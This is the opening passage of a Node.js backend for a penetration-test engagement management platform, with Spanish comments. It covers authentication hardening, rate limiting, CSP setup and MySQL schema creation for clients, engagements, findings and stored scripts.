// Copyright (c) 2026 Eduardo Emiliano Alaniz - 
// SPDX-License-Identifier: AGPL-3.0-only
// https://github.com/allsafe-ar/gungnir-community

"use strict";
const path = require("path");
require("dotenv").config({ path: path.join(__dirname, ".env") });

const express  = require("express");
// Que ningún error de una ruta async pueda tirar el proceso (ver async-seguro.js).
require("./async-seguro").instalar();
const jwt      = require("jsonwebtoken");
const bcrypt   = require("bcryptjs");
const cors     = require("cors");
const helmet   = require("helmet");
const mysql    = require("mysql2/promise");
const { v4: uuidv4 } = require("uuid");
const multer   = require("multer");
const fs       = require("fs");
const rateLimit = require("express-rate-limit");
const AdmZip   = require("adm-zip");
const https    = require("https");

// ── Integration modules ───────────────────────────────────────────────────────
const reconInt   = require("./integrations/recon");
const correo         = require("./correo");
const notificaciones = require("./notificaciones");
const { CATALOGOS: METODOLOGIAS } = require("./data/metodologias");
const inventarioCommunity = require("./inventario-community");
const vulnerabilidades    = require("./vulnerabilidades");

const UPLOADS_DIR = path.join(__dirname, "..", "uploads");
if (!fs.existsSync(UPLOADS_DIR)) fs.mkdirSync(UPLOADS_DIR, { recursive: true });

// ── Config ────────────────────────────────────────────────────────────────────
const PORT       = process.env.PORT       || 3006;
const JWT_SECRET = process.env.JWT_SECRET || "";

// 🔴 El secreto que firma las sesiones. Se rechaza vacío, corto (menos de 32) o igual a un
// valor de ejemplo conocido: quien copia el .env.example sin cambiarlo arrancaba con un
// secreto público, y cualquiera podía firmarse una sesión de administrador.
const SECRETOS_DE_EJEMPLO = [
  "CHANGE_IN_PRODUCTION",
  "change_this_to_a_random_string_min_32_chars",
  "gjallar_jwt_secret_CHANGE_IN_PROD",
  "gjallar_jwt_secret_CHANGE_THIS_IN_PRODUCTION",
  "gungnir_jwt_CHANGE_IN_PROD",
  "cambiar_esto_por_un_secreto_de_al_menos_32_caracteres_random",
];
function motivoSecretoInseguro(s) {
  if (!s) return "no está configurado";
  if (s.length < 32) return "tiene menos de 32 caracteres";
  if (SECRETOS_DE_EJEMPLO.includes(s) || /change[_-]?(this|me|in[_-]?prod)|cambiar[_-]?esto/i.test(s))
    return "es un valor de ejemplo";
  return null;
}
if (motivoSecretoInseguro(JWT_SECRET)) {
  console.error(`[GUNGNIR] FATAL: JWT_SECRET ${motivoSecretoInseguro(JWT_SECRET)}. Generá uno con: openssl rand -hex 32`);
  process.exit(1);
}

// ── DB ────────────────────────────────────────────────────────────────────────
const db = mysql.createPool({
  host:            process.env.DB_HOST     || "localhost",
  port:            Number(process.env.DB_PORT) || 3306,
  user:            process.env.DB_USER     || "allsafe_gungnir",
  password:        process.env.DB_PASSWORD || "",
  database:        process.env.DB_NAME     || "allsafe_gungnir",
  waitForConnections: true,
  connectionLimit: 10,
  charset:         "utf8mb4",
});

const qRows = async (sql, p) => { const [r] = await db.execute(sql, p||[]); return r; };
const qRow  = async (sql, p) => { const r = await qRows(sql, p); return r[0]||null; };
const qRun  = (sql, p)       => db.execute(sql, p||[]);

/**
 * Corre `fn` dentro de una transacción, con una conexión propia del pool. `fn` recibe
 * `{ qRow, qRows, qRun }` sobre esa conexión: lo que se haga con el `qRun` global queda AFUERA.
 * Si `fn` lanza, se deshace todo. (Igual que en Gungnir Pro; la usa el módulo de Vulnerabilidades.)
 */
async function transaccion(fn) {
  const con = await db.getConnection();
  try {
    await con.beginTransaction();
    const txRows = async (sql, p) => { const [r] = await con.execute(sql, p || []); return r; };
    const tx = { qRows: txRows, qRow: async (sql, p) => (await txRows(sql, p))[0] || null, qRun: (sql, p) => con.execute(sql, p || []) };
    const r = await fn(tx);
    await con.commit();
    return r;
  } catch (e) {
    try { await con.rollback(); } catch (_) { /* la conexión ya no sirve: se libera igual */ }
    throw e;
  } finally { con.release(); }
}

// ── Audit log helper ──────────────────────────────────────────────────────────
async function auditLog(userId, username, action, entity, entityId, detail, ip) {
  try {
    await qRun(
      "INSERT INTO audit_logs (id,user_id,username,action,entity,entity_id,detail,ip) VALUES (?,?,?,?,?,?,?,?)",
      [uuidv4(), userId||null, username||null, action, entity||null, entityId||null, detail||null, ip||null]
    );
  } catch(e) { /* audit never breaks normal flow */ }
}

// ── Password policy ───────────────────────────────────────────────────────────
function validatePassword(pass) {
  if (!pass || pass.length < 8)    return "La contraseña debe tener al menos 8 caracteres.";
  if (!/[A-Z]/.test(pass))         return "Debe contener al menos una mayúscula.";
  if (!/[0-9]/.test(pass))         return "Debe contener al menos un número.";
  if (!/[^A-Za-z0-9]/.test(pass))  return "Debe contener al menos un carácter especial.";
  return null;
}

// ── TOTP ──────────────────────────────────────────────────────────────────────
/**
 * Segundo factor: se usa el módulo canónico, el mismo que los demás sistemas.
 *
 * ⛔ Acá vivía una implementación propia con **SHA-1 escrita a mano en JavaScript**, sin usar
 * `crypto`, y con una ventana de ±1 paso mientras el resto usaba ±2. Un usuario con el reloj
 * cuarenta segundos atrasado entraba en un sistema y era rechazado en este, sin explicación.
 *
 * ⛔ Y el secreto se generaba con `Math.random()`, que **no es un generador criptográfico**.
 * Un secreto de doble factor predecible no es un segundo factor. Ahora sale de
 * `crypto.randomBytes`.
 *
 * ⚠️ Esta copia fue la que **no estaba** en la lista de la prueba de equivalencia, así que la
 * prueba daba en verde diciendo que no quedaba ninguna implementación propia. Por eso la
 * prueba ahora **descubre** los backends en vez de leer una lista escrita a mano.
 */
const totpCanonico = require("./totp");
const verifyTotp = totpCanonico.verificar;
const generateTotpSecret = totpCanonico.generarSecreto;

// ── App ───────────────────────────────────────────────────────────────────────
const app = express();

// Proxies de confianza para X-Forwarded-For: "loopback" (el nginx de install.sh) salvo que
// TRUST_PROXY diga otra cosa. Con "1" fijo y el puerto publicado directo (docker-compose), el
// cliente elegía con la cabecera la IP del limitador y de la auditoría.
const TRUST_PROXY = process.env.TRUST_PROXY || "loopback";
app.set('trust proxy', TRUST_PROXY === "false" ? false : /^\d+$/.test(TRUST_PROXY) ? Number(TRUST_PROXY) : TRUST_PROXY);

// 1.5.2: el límite general era de 200 pedidos y se aplicaba a todo, también a los archivos del panel que sirve este
// mismo proceso. Con abrir unas cinco pantallas se gastaba y el panel quedaba en "Too many requests" 15 minutos.
// Ahora, como en Gungnir Pro: 1000 pedidos de API cada 15 minutos y, aparte, 30 intentos de inicio de sesión.
const limiter = rateLimit({ windowMs: 15*60*1000, max: 1000, standardHeaders: true, legacyHeaders: false });
app.use("/api/", limiter);
const loginLimiter = rateLimit({ windowMs: 15*60*1000, max: 30, standardHeaders: true, legacyHeaders: false,
  message: { error: "Demasiados intentos de inicio de sesión. Intentá en 15 minutos." } });

// 🔴 CSP: la que había bloqueaba el script en línea del tema y las fuentes de Google del panel
// compilado, y helmet le sumaba upgrade-insecure-requests, que rompe una instalación por HTTP.
// El script en línea se autoriza por su hash, calculado del index.html que se sirve.
function hashesDeScriptsEnLinea() {
  const candidatos = [path.join(__dirname, "public", "index.html"), path.join(__dirname, "..", "frontend", "dist", "index.html")];
  const archivo = candidatos.find(f => fs.existsSync(f));
  if (!archivo) return [];
  const html = fs.readFileSync(archivo, "utf8");
  return [...html.matchAll(/<script(?![^>]*\bsrc=)[^>]*>([\s\S]*?)<\/script>/gi)]
    .map(m => `'sha256-${require("crypto").createHash("sha256").update(m[1], "utf8").digest("base64")}'`);
}
app.use(helmet({
  contentSecurityPolicy: {
    useDefaults: false,
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc:  ["'self'", ...hashesDeScriptsEnLinea()],
      styleSrc:   ["'self'", "'unsafe-inline'", "https://fonts.googleapis.com"],
      fontSrc:    ["'self'", "data:", "https://fonts.gstatic.com"],
      imgSrc:     ["'self'", "data:", "blob:"],
      connectSrc: ["'self'"],
      objectSrc:  ["'none'"],
      baseUri:    ["'self'"],
      frameAncestors: ["'none'"],
      formAction: ["'self'"],
    }
  }
}));
app.use(cors({
  origin: process.env.CORS_ORIGIN || (process.env.NODE_ENV === "production" ? false : "http://localhost:5176"),
  credentials: true,
}));
app.use(express.json({ limit: "2mb" }));

// ── Auth middleware ───────────────────────────────────────────────────────────
// Roles que modifican un engagement (hallazgos, evidencias, alcance, objetivos, fases, logs).
// El lector es de solo lectura: con auth() a secas creaba y borraba igual que los demás.
const ESCRIBEN = ["admin", "auditor", "pentester"];

const RUTAS_CAMBIO_OBLIGATORIO = new Set(["/api/auth/change-password", "/api/auth/me", "/api/auth/theme"]);
function auth(roles = []) {
  return async (req, res, next) => {
    const h = req.headers.authorization;
    if (!h?.startsWith("Bearer ")) return res.status(401).json({ error: "Sin token" });
    try {
      const decoded = jwt.verify(h.slice(7), JWT_SECRET);
      const user = await qRow(
        "SELECT id, username, email, full_name, role, token_version, must_change_password FROM users WHERE id=? AND is_active=1",
        [decoded.id]
      );
      if (!user || user.token_version !== decoded.tv) return res.status(401).json({ error: "Token inválido" });
      // 🔴 U-11: con la contraseña inicial solo se puede cambiarla.
      if (user.must_change_password && !RUTAS_CAMBIO_OBLIGATORIO.has(req.originalUrl.split("?")[0]))
        return res.status(403).json({ error: "Tenés que cambiar la contraseña inicial antes de seguir.", mustChangePassword: true });
      if (roles.length && !roles.includes(user.role)) return res.status(403).json({ error: "Sin permiso" });
      req.user = user;
      next();
    } catch { return res.status(401).json({ error: "Token inválido" }); }
  };
}

const upload = multer({ dest: UPLOADS_DIR, limits: { fileSize: 50*1024*1024 } });

// ── Notificaciones de hallazgos (correo/webhook) ──────────────────────────────
// Config SMTP desde el entorno (Community es instalación simple); si no está, no se manda correo.
function leerConfigSMTP() {
  if (!process.env.SMTP_HOST || !process.env.SMTP_USER) return { sistema: "Gungnir" };
  return {
    host: process.env.SMTP_HOST,
    port: process.env.SMTP_PORT || 465,
    secure: String(process.env.SMTP_SECURE ?? "true") !== "false",
    user: process.env.SMTP_USER,
    pass: process.env.SMTP_PASS,
    from: process.env.SMTP_FROM || process.env.SMTP_USER,
    sistema: "Gungnir",
  };
}
// `staffOnly` no aplica en Community (instalación simple, sin multi-tenant): el admin ya está
// filtrado por auth(["admin"]) en las rutas de config.
notificaciones.montar(app, { auth, staffOnly: () => true, qRow, qRun, auditLog });
const _notificador = notificaciones.crear({
  qRow, correo, leerConfigSMTP,
  rutaLogo: __dirname + "/assets/allsafe-mail.png",
  urlBase: process.env.APP_URL || "",
});
const notificarHallazgo = _notificador.avisarHallazgo;

// ── DB Init ───────────────────────────────────────────────────────────────────
async function initDB() {
  // Usuarios
  await qRun(`CREATE TABLE IF NOT EXISTS users (
    id VARCHAR(36) PRIMARY KEY,
    username VARCHAR(80) NOT NULL UNIQUE,
    email VARCHAR(120) NOT NULL UNIQUE,
    full_name VARCHAR(120) NOT NULL DEFAULT '',
    password_hash VARCHAR(255) NOT NULL,
    role ENUM('admin','auditor','pentester','lector') NOT NULL DEFAULT 'pentester',
    is_active TINYINT(1) NOT NULL DEFAULT 1,
    token_version INT NOT NULL DEFAULT 0,
    totp_secret VARCHAR(64),
    totp_enabled TINYINT(1) NOT NULL DEFAULT 0,
    failed_attempts INT NOT NULL DEFAULT 0,
    locked_until DATETIME,
    last_login DATETIME,
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Clientes
  await qRun(`CREATE TABLE IF NOT EXISTS clients (
    id VARCHAR(36) PRIMARY KEY,
    name VARCHAR(200) NOT NULL,
    industry VARCHAR(100),
    size ENUM('small','medium','large','enterprise'),
    country VARCHAR(100),
    contact_name VARCHAR(120),
    contact_email VARCHAR(120),
    contact_phone VARCHAR(50),
    exec_contact_name VARCHAR(120),
    exec_contact_email VARCHAR(120),
    nda_signed TINYINT(1) NOT NULL DEFAULT 0,
    nda_file VARCHAR(255),
    notes TEXT,
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Migración: columnas para integración CRM
  try { await qRun("ALTER TABLE users ADD COLUMN theme VARCHAR(10) NOT NULL DEFAULT 'system'"); } catch(_) {}
  try { await qRun("ALTER TABLE users ADD COLUMN totp_ultimo_paso BIGINT NULL"); } catch(_) {}
  try { await qRun("ALTER TABLE users ADD COLUMN must_change_password TINYINT(1) NOT NULL DEFAULT 0"); } catch(_) {}
  try { await qRun("ALTER TABLE clients ADD COLUMN crm_id VARCHAR(36) NULL"); } catch(_) {}
  try { await qRun("ALTER TABLE clients ADD COLUMN crm_synced_at DATETIME NULL"); } catch(_) {}

  // Engagements
  await qRun(`CREATE TABLE IF NOT EXISTS engagements (
    id VARCHAR(36) PRIMARY KEY,
    client_id VARCHAR(36) NOT NULL,
    title VARCHAR(200) NOT NULL,
    codename VARCHAR(80),
    type ENUM('external_pt','internal_pt','web_app','api','mobile','red_team','social_eng','physical') NOT NULL DEFAULT 'web_app',
    methodology ENUM('ptes','owasp_wstg','nist','red_team_mitre') NOT NULL DEFAULT 'ptes',
    status ENUM('planned','in_progress','reporting','qa','delivered','archived') NOT NULL DEFAULT 'planned',
    current_phase ENUM('planning','recon','scanning','exploitation','post_exploitation','reporting') DEFAULT 'planning',
    start_date DATE,
    end_date DATE,
    lead_id VARCHAR(36),
    rules_of_engagement TEXT,
    emergency_contacts JSON,
    auth_letter_file VARCHAR(255),
    notes TEXT,
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    FOREIGN KEY (client_id) REFERENCES clients(id) ON DELETE RESTRICT
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Fases por engagement
  await qRun(`CREATE TABLE IF NOT EXISTS phases (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    phase_type ENUM('planning','recon','scanning','exploitation','post_exploitation','reporting') NOT NULL,
    status ENUM('not_started','in_progress','completed') NOT NULL DEFAULT 'not_started',
    started_at DATETIME,
    completed_at DATETIME,
    notes TEXT,
    UNIQUE KEY uq_eng_phase (engagement_id, phase_type),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Alcance
  await qRun(`CREATE TABLE IF NOT EXISTS scope_items (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    type ENUM('ip','cidr','domain','url','application','other') NOT NULL DEFAULT 'domain',
    value VARCHAR(500) NOT NULL,
    in_scope TINYINT(1) NOT NULL DEFAULT 1,
    notes TEXT,
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Operation logs
  await qRun(`CREATE TABLE IF NOT EXISTS operation_logs (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    phase_type ENUM('planning','recon','scanning','exploitation','post_exploitation','reporting') NOT NULL,
    logged_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    target VARCHAR(500),
    tool VARCHAR(100),
    command TEXT,
    notes TEXT,
    created_by VARCHAR(36),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Hallazgos
  await qRun(`CREATE TABLE IF NOT EXISTS findings (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    phase_type ENUM('planning','recon','scanning','exploitation','post_exploitation','reporting'),
    template_id VARCHAR(36),
    title VARCHAR(500) NOT NULL,
    description LONGTEXT,
    steps_to_reproduce LONGTEXT,
    affected_asset VARCHAR(500),
    cvss_vector_31 VARCHAR(100),
    cvss_score_31 DECIMAL(4,2),
    cvss_vector_40 VARCHAR(200),
    cvss_score_40 DECIMAL(4,2),
    severity ENUM('critical','high','medium','low','info') NOT NULL DEFAULT 'medium',
    business_risk ENUM('high','medium','low') DEFAULT 'medium',
    exploitability ENUM('proven','functional','poc','theoretical') DEFAULT 'theoretical',
    cwe_id VARCHAR(20),
    cwe_name VARCHAR(200),
    owasp_category VARCHAR(100),
    owasp_year VARCHAR(10),
    mitre_tactic VARCHAR(100),
    mitre_technique_id VARCHAR(20),
    mitre_technique_name VARCHAR(200),
    recommendation LONGTEXT,
    executive_summary TEXT,
    references_list JSON,
    status ENUM('open','in_remediation','fixed','accepted') NOT NULL DEFAULT 'open',
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Evidencias
  await qRun(`CREATE TABLE IF NOT EXISTS evidences (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    finding_id VARCHAR(36),
    phase_type VARCHAR(30),
    filename VARCHAR(255) NOT NULL,
    original_name VARCHAR(255),
    file_type VARCHAR(100),
    file_size INT,
    caption TEXT,
    uploaded_by VARCHAR(36),
    uploaded_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE,
    FOREIGN KEY (finding_id) REFERENCES findings(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Equipo del engagement
  await qRun(`CREATE TABLE IF NOT EXISTS engagement_team (
    engagement_id VARCHAR(36) NOT NULL,
    user_id VARCHAR(36) NOT NULL,
    role ENUM('lead','pentester','reviewer') NOT NULL DEFAULT 'pentester',
    PRIMARY KEY (engagement_id, user_id),
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS settings (
    \`key\`   VARCHAR(100) NOT NULL PRIMARY KEY,
    \`value\` TEXT,
    updated_at DATETIME DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS audit_logs (
    id         VARCHAR(36) NOT NULL PRIMARY KEY,
    user_id    VARCHAR(36),
    username   VARCHAR(80),
    action     VARCHAR(100) NOT NULL,
    entity     VARCHAR(80),
    entity_id  VARCHAR(36),
    detail     TEXT,
    ip         VARCHAR(64),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_created (created_at DESC),
    INDEX idx_user (user_id)
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Migración de roles (lead→auditor, analyst→pentester, viewer→lector) ──────
  try {
    // Ampliar ENUM para que incluya valores viejos y nuevos simultáneamente
    await qRun(`ALTER TABLE users MODIFY COLUMN role ENUM('admin','lead','analyst','auditor','pentester','lector','viewer') NOT NULL DEFAULT 'pentester'`);
    await qRun(`UPDATE users SET role='auditor'   WHERE role='lead'`);
    await qRun(`UPDATE users SET role='pentester' WHERE role='analyst'`);
    await qRun(`UPDATE users SET role='lector'    WHERE role='viewer'`);
    await qRun(`ALTER TABLE users MODIFY COLUMN role ENUM('admin','auditor','pentester','lector') NOT NULL DEFAULT 'pentester'`);
  } catch(e) { /* ya migrado o no necesario */ }

  // ── Finding Templates ─────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS finding_templates (
    id VARCHAR(36) PRIMARY KEY,
    title VARCHAR(500) NOT NULL,
    category VARCHAR(100),
    severity ENUM('critical','high','medium','low','info') NOT NULL DEFAULT 'medium',
    description LONGTEXT,
    steps_to_reproduce LONGTEXT,
    recommendation LONGTEXT,
    cwe_id VARCHAR(20),
    cwe_name VARCHAR(200),
    owasp_category VARCHAR(100),
    cvss_vector_31 VARCHAR(100),
    cvss_score_31 DECIMAL(4,2),
    references_list JSON,
    is_builtin TINYINT(1) NOT NULL DEFAULT 0,
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── API Keys ──────────────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS api_keys (
    id VARCHAR(36) PRIMARY KEY,
    name VARCHAR(200) NOT NULL,
    key_hash VARCHAR(255) NOT NULL,
    key_prefix VARCHAR(16) NOT NULL,
    user_id VARCHAR(36) NOT NULL,
    permissions JSON,
    last_used DATETIME,
    expires_at DATETIME,
    is_active TINYINT(1) NOT NULL DEFAULT 1,
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (user_id) REFERENCES users(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Custom phases (trabajos no-pentesting) ────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS custom_phases (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    name VARCHAR(200) NOT NULL,
    description TEXT,
    work_plan TEXT,
    status ENUM('not_started','in_progress','completed') NOT NULL DEFAULT 'not_started',
    order_index INT NOT NULL DEFAULT 0,
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP ON UPDATE CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS custom_phase_docs (
    id VARCHAR(36) PRIMARY KEY,
    phase_id VARCHAR(36) NOT NULL,
    engagement_id VARCHAR(36) NOT NULL,
    filename VARCHAR(500) NOT NULL,
    original_name VARCHAR(500) NOT NULL,
    file_type VARCHAR(200),
    file_size INT,
    caption VARCHAR(500),
    uploaded_by VARCHAR(36),
    uploaded_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (phase_id) REFERENCES custom_phases(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS custom_phase_updates (
    id VARCHAR(36) PRIMARY KEY,
    phase_id VARCHAR(36) NOT NULL,
    content TEXT NOT NULL,
    created_by VARCHAR(36),
    author_name VARCHAR(100),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (phase_id) REFERENCES custom_phases(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Imágenes adjuntas a actualizaciones
  await qRun(`CREATE TABLE IF NOT EXISTS custom_phase_update_images (
    id VARCHAR(36) PRIMARY KEY,
    update_id VARCHAR(36) NOT NULL,
    filename VARCHAR(500) NOT NULL,
    original_name VARCHAR(500) NOT NULL,
    file_size INT,
    uploaded_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (update_id) REFERENCES custom_phase_updates(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // Técnicas / herramientas utilizadas en un engagement
  await qRun(`CREATE TABLE IF NOT EXISTS engagement_techniques (
    id VARCHAR(36) PRIMARY KEY,
    engagement_id VARCHAR(36) NOT NULL,
    custom_phase_id VARCHAR(36),
    phase_type VARCHAR(50),
    mitre_id VARCHAR(20),
    name VARCHAR(200) NOT NULL,
    tactic VARCHAR(100),
    tool VARCHAR(200),
    notes TEXT,
    added_by VARCHAR(36),
    added_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id) ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Scripts custom ───────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS scripts (
    id VARCHAR(36) PRIMARY KEY,
    name VARCHAR(255) NOT NULL,
    description TEXT,
    category VARCHAR(100) NOT NULL DEFAULT 'General',
    platform ENUM('linux','windows','cross') NOT NULL DEFAULT 'linux',
    language ENUM('bash','powershell','python','batch') NOT NULL DEFAULT 'bash',
    content LONGTEXT NOT NULL,
    mitre_ids JSON,
    related_tools JSON,
    tags JSON,
    notes TEXT,
    severity ENUM('info','low','medium','high','critical') NOT NULL DEFAULT 'info',
    script_type ENUM('detection','exploitation','enum','privesc','persistence','lateral','exfil','wireless') NOT NULL DEFAULT 'detection',
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (created_by) REFERENCES users(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Arsenal custom ────────────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS arsenal_tools (
    id VARCHAR(36) PRIMARY KEY,
    key_name VARCHAR(100) UNIQUE NOT NULL,
    label VARCHAR(255) NOT NULL,
    description TEXT,
    arsenal_cat VARCHAR(50) NOT NULL DEFAULT 'util',
    kali ENUM('yes','partial','no') NOT NULL DEFAULT 'no',
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (created_by) REFERENCES users(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS arsenal_commands (
    id VARCHAR(36) PRIMARY KEY,
    tool_key VARCHAR(100) NOT NULL,
    phase ENUM('recon','scanning','exploitation','post_exploitation','general') NOT NULL DEFAULT 'general',
    category VARCHAR(255) NOT NULL DEFAULT 'General',
    title VARCHAR(255) NOT NULL,
    command TEXT NOT NULL,
    description TEXT,
    tags JSON,
    notes TEXT,
    mitre_id VARCHAR(20),
    created_by VARCHAR(36),
    created_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (created_by) REFERENCES users(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Attack Map - Targets ──────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS engagement_targets (
    id              VARCHAR(36)   NOT NULL PRIMARY KEY,
    engagement_id   VARCHAR(36)   NOT NULL,
    ip_address      VARCHAR(45)   DEFAULT NULL,
    fqdn            VARCHAR(255)  DEFAULT NULL,
    url_address     VARCHAR(1024) DEFAULT NULL,
    os_type         ENUM('windows','windowsserver','linux','ubuntu','debian','kali','parrot','arch','fedora','redhat','macos',
                         'router','server','firewall','switch','printer','nas','iot','camera','android','ios','freebsd','other')
                    NOT NULL DEFAULT 'other',
    owned           TINYINT(1)    NOT NULL DEFAULT 0,
    jumped_from_id  VARCHAR(36)   DEFAULT NULL,
    notes           TEXT,
    x_position      FLOAT         DEFAULT NULL,
    y_position      FLOAT         DEFAULT NULL,
    created_at      DATETIME      NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (engagement_id)  REFERENCES engagements(id) ON DELETE CASCADE,
    FOREIGN KEY (jumped_from_id) REFERENCES engagement_targets(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS target_ports (
    id            VARCHAR(36)  NOT NULL PRIMARY KEY,
    target_id     VARCHAR(36)  NOT NULL,
    engagement_id VARCHAR(36)  NOT NULL,
    port_number   INT          NOT NULL,
    protocol      ENUM('tcp','udp','sctp') NOT NULL DEFAULT 'tcp',
    state         VARCHAR(20)  NOT NULL DEFAULT 'open',
    service_name  VARCHAR(100) DEFAULT NULL,
    product       VARCHAR(255) DEFAULT NULL,
    version       VARCHAR(255) DEFAULT NULL,
    extra_info    TEXT         DEFAULT NULL,
    created_at    DATETIME     NOT NULL DEFAULT CURRENT_TIMESTAMP,
    UNIQUE KEY unique_port (target_id, port_number, protocol),
    FOREIGN KEY (target_id)     REFERENCES engagement_targets(id) ON DELETE CASCADE,
    FOREIGN KEY (engagement_id) REFERENCES engagements(id)        ON DELETE CASCADE
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  // ── Overrides de built-ins ────────────────────────────────────────────────
  await qRun(`CREATE TABLE IF NOT EXISTS cmd_overrides (
    item_id VARCHAR(100) PRIMARY KEY,
    title VARCHAR(255),
    command TEXT,
    description TEXT,
    phase VARCHAR(50),
    category VARCHAR(255),
    tags JSON,
    notes TEXT,
    mitre_id VARCHAR(20),
    hidden TINYINT(1) NOT NULL DEFAULT 0,
    updated_by VARCHAR(36),
    updated_at DATETIME NOT NULL DEFAULT CURRENT_TIMESTAMP,
    FOREIGN KEY (updated_by) REFERENCES users(id) ON DELETE SET NULL
  ) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4`);

  await qRun(`CREATE TABLE IF NOT EXISTS script_overrides (
    item_id VARCHAR(100) PRIMARY KEY,
    name VARCHAR(255),
    description TEXT,
    category VARCHAR(100),
